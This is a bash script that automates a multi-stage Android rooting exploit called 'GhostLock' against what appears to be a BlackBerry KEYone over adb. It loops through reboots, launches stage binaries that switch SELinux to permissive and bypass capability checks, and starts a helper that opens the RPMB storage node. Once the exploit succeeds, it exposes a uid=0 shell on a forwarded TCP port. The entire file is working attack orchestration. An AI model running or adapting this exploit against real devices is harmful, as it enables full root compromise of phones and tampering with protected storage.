#!/bin/bash
# keyone-rootd.sh - persistently try to win a GhostLock root window and expose
# a uid=0 shell on 127.0.0.1:$PORT (through adb forward).
#
# Options:
#   --once             exit after the first root window is obtained
#   --interactive      on root, drop into an interactive line shell
#   --run "CMD"        on root, run CMD once (system binaries only)
#   --port N           shell port (default 4444)
#   --log FILE         log file (default /tmp/keyone-rootd.log)
#   --no-reboot        do not reboot between cycles (use current boot)
#   --max-cycles N     stop after N cycles (0 = unlimited)
set -u
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
PORT=${KONE_PORT:-4444}
LOG=${KONE_LOG:-/tmp/keyone-rootd.log}
ONCE=0; INTERACTIVE=0; RUN_CMD=""; REBOOT=1; MAX=0
while [ $# -gt 0 ]; do
  case "$1" in
    --once) ONCE=1 ;;
    --interactive) INTERACTIVE=1; ONCE=1 ;;
    --run) RUN_CMD=${2:-}; shift ;;
    --port) PORT=${2:-4444}; shift ;;
    --log) LOG=${2:-/tmp/keyone-rootd.log}; shift ;;
    --no-reboot) REBOOT=0 ;;
    --max-cycles) MAX=${2:-0}; shift ;;
    -h|--help) sed -n '2,15p' "$0"; exit 0 ;;
    *) echo "unknown option: $1" >&2; exit 2 ;;
  esac
  shift
done

log(){ printf '[%s] %s\n' "$(date '+%F %T')" "$*" | tee -a "$LOG"; }
state(){ adb get-state 2>/dev/null || true; }
ge(){ timeout 25 adb shell getenforce 2>/dev/null | tr -d '\r'; }
wait_dev(){ timeout 300 adb wait-for-device >/dev/null 2>&1; }
boot_done(){ timeout 120 adb shell 'i=0; while [ $i -lt 90 ]; do [ "$(getprop sys.boot_completed)" = 1 ] && exit 0; sleep 1; i=$((i+1)); done; exit 1' >/dev/null 2>&1; }
forward(){ adb forward "tcp:$PORT" "tcp:$PORT" >/dev/null 2>&1 || true; }
check_root(){ forward; python3 "$ROOT/tools/kone.py" --check --port "$PORT" >/dev/null 2>&1; }
stage2(){ adb shell "cd /data/local/tmp && rm -f rootshell_up; nohup ./$1 > /data/local/tmp/$1.log 2>&1 &" >/dev/null 2>&1; }

boot_id(){ timeout 12 adb shell cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d '\r'; }

# The MMC helper must be exec'd BEFORE the capable hook is emptied:
# PathTrust blocks exec from /data once the capable() bypass is active
# (verified: "setsid: exec ./mmc_one: Operation not permitted" in a live
# window). Re-start it on every boot the cycle touches.
helper_running(){ timeout 12 adb shell 'pgrep -x mmc_one >/dev/null 2>&1' >/dev/null 2>&1; }
start_helper(){
  helper_running && return 0
  adb shell 'cd /data/local/tmp && (setsid ./mmc_one > mmc_one.log 2>&1 &); exit 0' >/dev/null 2>&1
}

stage2_retry_window(){ # $1 seconds, $2 expected boot_id, $3 retry interval (s)
  # Keep re-launching the stage-2 variant inside the window: a single
  # attempt often misses; the phone reboots ~40 s after stage 1, so retry
  # fast. Abort as soon as the root shell answers or the boot_id changes.
  local i=5 d=${1:-120} iv=${3:-40}
  while [ $i -lt "$d" ]; do
    check_root && return 0
    local b; b=$(boot_id)
    if [ -n "$b" ] && [ "$b" != "$2" ]; then return 1; fi
    if [ $((i % iv)) -eq 0 ]; then stage2 ghostlock-rootsh2; fi
    sleep 5; i=$((i+5))
  done
  return 1
}

wait_window(){ # $1 seconds, $2 expected boot_id (optional)
  # Tolerate adbd going offline after the exploit: the on-device helper
  # (started pre-window) still needs the window to stay open, so do not
  # abort early just because adb is unreachable. Do abort when the phone
  # rebooted (boot_id changed) - the permissive write is gone.
  local i=0 d=${1:-150}
  while [ $i -lt "$d" ]; do
    check_root && return 0
    if [ -n "${2:-}" ]; then
      local b; b=$(boot_id)
      if [ -n "$b" ] && [ "$b" != "$2" ]; then return 1; fi
    fi
    sleep 3; i=$((i+3))
  done
  return 1
}

cycle(){
  if [ "$REBOOT" = 1 ]; then timeout 20 adb reboot >/dev/null 2>&1 || true; fi
  wait_dev || { log "no device"; return 1; }
  boot_done || true
  adb shell 'rm -f /data/local/tmp/ghost_written /data/local/tmp/selinux.log /data/local/tmp/rootshell_up /data/local/tmp/.rootsh /data/local/tmp/.rootsh2 /data/local/tmp/root_ok /data/local/tmp/root_proof; sync' >/dev/null 2>&1
  start_helper
  log "memory gate"
  timeout 330 adb shell 'sh /data/local/tmp/wait_mem.sh 45000 100' >/dev/null 2>&1
  start_helper
  # Capable-first: ghostlock-rootsh2 wins reliably on a fresh boot, while
  # stage 1 (selinux_enforcing=0) tends to panic the phone ~40 s later. Win
  # the capable window first, then run stage 1 inside it; the pre-started
  # mmc helper opens the rpmb node as soon as SELinux goes permissive.
  local bid; bid=$(boot_id)
  log "stage 2 first (capable) boot=${bid:-?}"
  stage2 ghostlock-rootsh
  stage2 ghostlock-rootsh2
  if stage2_retry_window 120 "$bid" 40; then
    log "capable window; stage 1 (permissive) in-window"
    adb shell 'nohup /data/local/tmp/ghostlock-selinux > /data/local/tmp/selinux.log 2>&1 &' >/dev/null 2>&1
    timeout 90 adb shell 'i=0; while [ $i -lt 60 ]; do [ -f /data/local/tmp/ghost_written ] && break; sleep 1; i=$((i+1)); done' >/dev/null 2>&1
    local g; g=$(ge)
    log "post-stage1 GE=${g:-offline}"
    return 0
  fi
  log "capable-first missed; stage 1 first fallback"
  start_helper
  adb shell 'nohup /data/local/tmp/ghostlock-selinux > /data/local/tmp/selinux.log 2>&1 &' >/dev/null 2>&1
  timeout 100 adb shell 'i=0; while [ $i -lt 75 ]; do [ -f /data/local/tmp/ghost_written ] && break; sleep 1; i=$((i+1)); done' >/dev/null 2>&1
  if [ "$(state)" != "device" ]; then
    log "adbd dropped after stage 1; waiting up to 60s"
    timeout 60 adb wait-for-device >/dev/null 2>&1 || true
  fi
  local g2; g2=$(ge)
  if [ "$g2" != "Permissive" ]; then log "stage 1 lost (GE=${g2:-offline})"; return 1; fi
  start_helper   # stage 1 may have won on a boot the helper is not on
  bid=$(boot_id)
  log "permissive; stage 2 (capable) boot=${bid:-?}"
  stage2 ghostlock-rootsh
  stage2 ghostlock-rootsh2
  if stage2_retry_window 120 "$bid" 20; then return 0; fi
  return 1
}

: > "$LOG" 2>/dev/null || true
log "keyone-rootd start (port=$PORT reboot=$REBOOT once=$ONCE max=$MAX)"
wait_dev || { log "no device at start"; exit 1; }
boot_done || true
log "installing on-device artifacts"
bash "$ROOT/tools/keyone-install.sh" >>"$LOG" 2>&1 || log "install failed (continuing)"

n=0
while :; do
  n=$((n+1))
  log "cycle $n"
  if cycle; then
    ID=$(python3 "$ROOT/tools/kone.py" --port "$PORT" 'id' 2>/dev/null | tr -d '\n')
    log "ROOT WINDOW ACQUIRED: $ID"
    date +%s > /tmp/keyone-rooted
    if [ -n "$RUN_CMD" ]; then
      log "run: $RUN_CMD"
      python3 "$ROOT/tools/kone.py" --port "$PORT" "$RUN_CMD" 2>&1 | tee -a "$LOG"
    fi
    if [ "$INTERACTIVE" = 1 ]; then
      exec python3 "$ROOT/tools/kone.py" --shell --port "$PORT"
    fi
    if [ "$ONCE" = 1 ]; then log "once: exiting with root window open"; exit 0; fi
    log "holding window; will re-arm when it ends"
    while check_root; do sleep 5; done
    log "root window ended"
  fi
  if [ "$MAX" -gt 0 ] && [ "$n" -ge "$MAX" ]; then log "max cycles reached"; exit 1; fi
done
